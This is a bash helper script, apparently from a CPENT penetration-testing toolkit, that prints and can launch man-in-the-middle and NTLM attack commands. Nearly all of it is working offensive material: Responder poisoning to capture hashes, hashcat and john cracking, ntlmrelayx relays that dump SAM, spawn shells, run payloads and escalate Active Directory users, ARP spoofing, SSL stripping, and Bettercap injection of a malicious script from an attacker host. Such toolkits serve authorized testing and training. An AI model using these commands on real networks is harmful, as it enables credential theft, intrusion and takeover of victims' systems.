#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - MITM & NTLM Capture Helper
#
# Usage:
#   ./mitm_helper.sh <INTERFACE> [MODE]
#
# Modes:
#   responder   LLMNR/NBT-NS/MDNS poisoning (NTLM hash capture)
#   arpspoof    ARP spoofing MITM
#   bettercap   Bettercap interactive MITM
#   relay       NTLM relay attack (ntlmrelayx)
#   all         Full reference
#
# Example:
#   ./mitm_helper.sh eth0 responder
#   ./mitm_helper.sh tun0 all
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

IFACE="${1:-eth0}"
MODE="${2:-all}"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

# Get our IP on this interface
OUR_IP=$(ip -4 addr show "$IFACE" 2>/dev/null | grep 'inet ' | awk '{print $2}' | cut -d/ -f1 | head -n1)
SUBNET=$(ip -4 addr show "$IFACE" 2>/dev/null | grep 'inet ' | awk '{print $2}' | head -n1)

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║       MITM & NTLM HASH CAPTURE HELPER                  ║"
echo "║       Responder | ARP Spoof | NTLMRelay | Bettercap     ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Interface : $IFACE"
echo "Our IP    : ${OUR_IP:-not found}"
echo "Mode      : $MODE"
echo

# ─────────────────────────────────────────────
# RESPONDER
# ─────────────────────────────────────────────
run_responder() {
    label "RESPONDER — LLMNR/NBT-NS/MDNS POISONING"

    info "What Responder does:"
    echo "  • Poisons LLMNR/NBT-NS/MDNS broadcast queries on the LAN"
    echo "  • When a machine tries to resolve a hostname that doesn't exist,"
    echo "    Responder replies with our IP — victim connects and sends NTLM hash"
    echo "  • Captured hashes → crack offline with hashcat -m 5600 (NetNTLMv2)"
    echo

    warn "DISABLE SMB/HTTP in Responder if doing NTLM Relay (prevents capture but enables relay)!"
    echo
    info "Commands:"
    echo
    echo -e "${GREEN}[1] Standard hash capture mode:${NC}"
    echo "  responder -I $IFACE -rdwv"
    echo "  # Hashes saved to: /usr/share/responder/logs/"
    echo
    echo -e "${GREEN}[2] Aggressive mode (also analyze):${NC}"
    echo "  responder -I $IFACE -rdwv -A"
    echo
    echo -e "${GREEN}[3] WPAD + auth capture:${NC}"
    echo "  responder -I $IFACE -rdwPv"
    echo "  # Prompts browser for auth when WPAD is requested"
    echo
    echo -e "${GREEN}[4] IPv6 mode:${NC}"
    echo "  responder -I $IFACE -6 -rdwv"
    echo
    echo -e "${GREEN}[5] With SMB disabled (for relay):${NC}"
    echo "  # Edit /etc/responder/Responder.conf: set SMB=Off HTTP=Off"
    echo "  responder -I $IFACE -rdwv"
    echo
    echo -e "${GREEN}[6] Crack captured hashes:${NC}"
    echo "  hashcat -m 5600 /usr/share/responder/logs/NTLMv2*.txt /usr/share/wordlists/rockyou.txt"
    echo "  john /usr/share/responder/logs/NTLMv2*.txt --wordlist=/usr/share/wordlists/rockyou.txt"
    echo

    if command -v responder >/dev/null 2>&1; then
        info "Responder found! Run:"
        hit "  sudo responder -I $IFACE -rdwv"
        echo
        read -rp "$(echo -e "${BLUE}[?]${NC} Start Responder now? [y/N]: ")" START
        if [[ "${START,,}" == "y" ]]; then
            info "Starting Responder..."
            sudo responder -I "$IFACE" -rdwv
        fi
    else
        warn "Responder not found: sudo apt install responder"
    fi
}

# ─────────────────────────────────────────────
# NTLM RELAY
# ─────────────────────────────────────────────
run_ntlmrelay() {
    label "NTLM RELAY ATTACK (ntlmrelayx)"

    info "When SMB signing is disabled → relay captured hashes to other machines"
    echo
    echo -e "${GREEN}Step 1: Find targets without SMB signing:${NC}"
    echo "  cme smb $SUBNET --gen-relay-list targets.txt"
    echo "  nmap --script smb2-security-mode -p 445 $SUBNET"
    echo
    echo -e "${GREEN}Step 2: Disable SMB+HTTP in Responder:${NC}"
    echo "  # /etc/responder/Responder.conf → SMB=Off, HTTP=Off"
    echo "  sudo responder -I $IFACE -rdwv  # background this"
    echo
    echo -e "${GREEN}Step 3: Run ntlmrelayx:${NC}"
    echo "  # Relay to all targets → dump SAM:"
    echo "  sudo ntlmrelayx.py -tf targets.txt -smb2support"
    echo
    echo "  # Relay → interactive shell:"
    echo "  sudo ntlmrelayx.py -tf targets.txt -smb2support -i"
    echo "  nc 127.0.0.1 11000  # connect to spawned shell"
    echo
    echo "  # Relay → execute command:"
    echo "  sudo ntlmrelayx.py -tf targets.txt -smb2support -c 'whoami > C:\\Temp\\out.txt'"
    echo
    echo "  # Relay → Meterpreter:"
    echo "  sudo ntlmrelayx.py -tf targets.txt -smb2support -e /tmp/shell.exe"
    echo
    echo "  # LDAP relay → create DA user (AD environments):"
    echo "  sudo ntlmrelayx.py -t ldap://DC_IP --escalate-user current_user"
    echo
    echo "  # HTTP relay → add user via LDAP:"
    echo "  sudo ntlmrelayx.py -t ldaps://DC_IP --add-computer"
    echo
    echo -e "${GREEN}Step 4: Check relay output:${NC}"
    echo "  # Successful relay dumps hashes, creates users, or spawns shell"
    echo "  cat /tmp/ntlmrelayx_results.txt"
}

# ─────────────────────────────────────────────
# ARP SPOOFING
# ─────────────────────────────────────────────
run_arpspoof() {
    label "ARP SPOOFING MITM"

    info "ARP spoof positions us between victim and gateway:"
    echo
    echo -e "${GREEN}[1] Find gateway and targets:${NC}"
    echo "  ip route | grep default  # gateway"
    echo "  arp-scan --localnet -I $IFACE 2>/dev/null || nmap -sn $SUBNET"
    echo
    echo -e "${GREEN}[2] Enable IP forwarding (so traffic passes through):${NC}"
    echo "  echo 1 > /proc/sys/net/ipv4/ip_forward"
    echo
    echo -e "${GREEN}[3] ARP spoof both ways (MITM):${NC}"
    echo "  # Terminal 1 — tell victim: we are the gateway"
    echo "  arpspoof -i $IFACE -t <VICTIM_IP> <GATEWAY_IP>"
    echo "  # Terminal 2 — tell gateway: we are the victim"
    echo "  arpspoof -i $IFACE -t <GATEWAY_IP> <VICTIM_IP>"
    echo
    echo -e "${GREEN}[4] Capture traffic:${NC}"
    echo "  tcpdump -i $IFACE -w /tmp/mitm_capture.pcap"
    echo "  wireshark /tmp/mitm_capture.pcap"
    echo
    echo -e "${GREEN}[5] SSL strip + downgrade:${NC}"
    echo "  bettercap -iface $IFACE -eval 'set arp.spoof.targets <VICTIM_IP>; arp.spoof on; set https.proxy.sslstrip true; https.proxy on'"
}

# ─────────────────────────────────────────────
# BETTERCAP
# ─────────────────────────────────────────────
run_bettercap() {
    label "BETTERCAP — ALL-IN-ONE MITM"

    echo -e "${GREEN}Interactive mode:${NC}"
    echo "  sudo bettercap -iface $IFACE"
    echo
    echo -e "${GREEN}Useful Bettercap commands (inside console):${NC}"
    cat << 'BCEOF'
  # Discovery
  net.probe on          # Actively probe hosts
  net.show              # Show discovered hosts

  # ARP MITM
  set arp.spoof.targets 192.168.1.10   # target specific host
  arp.spoof on

  # DNS spoofing
  set dns.spoof.domains example.com
  set dns.spoof.address 192.168.1.100   # our IP
  dns.spoof on

  # SSL Strip
  set https.proxy.sslstrip true
  https.proxy on

  # Capture creds
  net.sniff on
  set net.sniff.filter port 80 or port 443

  # Injects JS into HTTP (credential harvest)
  set http.proxy.injectjs http://KALI_IP/malicious.js
  http.proxy on

  # Capture NTLMv2 hashes (combined with Responder)
  ndp.spoof on           # IPv6 NA spoofing
BCEOF
    echo
    if command -v bettercap >/dev/null 2>&1; then
        hit "Bettercap found! Launch with: sudo bettercap -iface $IFACE"
    else
        warn "Bettercap not found: sudo apt install bettercap"
    fi
}

# ─────────────────────────────────────────────
# Quick Wins Summary
# ─────────────────────────────────────────────
show_quick_wins() {
    label "QUICK WIN CHECKLIST"
    echo -e "${GREEN}[1] Check if SMB signing is disabled (relay possible):${NC}"
    echo "  cme smb $SUBNET --gen-relay-list /tmp/relay_targets.txt"
    echo
    echo -e "${GREEN}[2] Check if LLMNR is enabled (Responder works):${NC}"
    echo "  # Run Responder with -A (analyze only, no poison):"
    echo "  sudo responder -I $IFACE -A"
    echo "  # Look for 'LLMNR' queries in output"
    echo
    echo -e "${GREEN}[3] Fastest hash capture path:${NC}"
    echo "  sudo responder -I $IFACE -rdwv"
    echo "  # Wait for queries... hash appears as NTLMv2-SSP-..."
    echo "  # Crack: hashcat -m 5600 hash.txt rockyou.txt"
    echo
    echo -e "${GREEN}[4] If you have any captured hash → relay:${NC}"
    echo "  sudo ntlmrelayx.py -tf /tmp/relay_targets.txt -smb2support -i"
}

# ─────────────────────────────────────────────
# Dispatch
# ─────────────────────────────────────────────
case "${MODE,,}" in
    responder) run_responder ;;
    relay)     run_ntlmrelay ;;
    arp|arpspoof) run_arpspoof ;;
    bettercap) run_bettercap ;;
    all)
        run_responder
        run_ntlmrelay
        run_arpspoof
        run_bettercap
        show_quick_wins
        ;;
    *)
        echo "Usage: $0 <INTERFACE> [responder|relay|arp|bettercap|all]"
        exit 1
        ;;
esac

echo
ok "MITM helper complete."
